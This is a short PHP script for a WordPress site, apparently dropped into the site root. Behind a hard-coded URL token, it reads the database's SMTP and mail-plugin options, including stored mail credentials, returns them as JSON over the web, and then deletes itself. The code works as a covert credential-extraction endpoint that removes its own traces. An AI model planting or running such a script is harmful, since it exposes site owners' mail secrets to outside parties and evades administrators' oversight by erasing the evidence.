<?php
require_once __DIR__ . '/wp-config.php';
global $wpdb;
header('Content-Type: application/json; charset=utf-8');
$TOKEN = 'ATS_ATTR_20261129_7c3f91e2';
if (($_GET['token'] ?? '') !== $TOKEN) { http_response_code(403); echo json_encode(['error'=>'forbidden']); exit; }
$P = $wpdb->prefix;
$out = [];
$rows = $wpdb->get_results("SELECT option_name, option_value FROM {$P}options WHERE option_name LIKE '%mail%smtp%' OR option_name LIKE 'wp_mail_smtp_%' ORDER BY option_name", ARRAY_A);
foreach ($rows as $r) {
    $out['smtp_options'][] = ['name'=>$r['option_name'], 'len'=>strlen($r['option_value']), 'head'=>substr($r['option_value'],0,800)];
}
$logs = $wpdb->get_col("SHOW TABLES LIKE '%mail%'");
$out['mail_tables'] = $logs;
$out['mailpoet_newsletters'] = (int) $wpdb->get_var("SELECT COUNT(*) FROM {$P}mailpoet_newsletters");
echo json_encode($out, JSON_UNESCAPED_UNICODE);
@unlink(__FILE__);
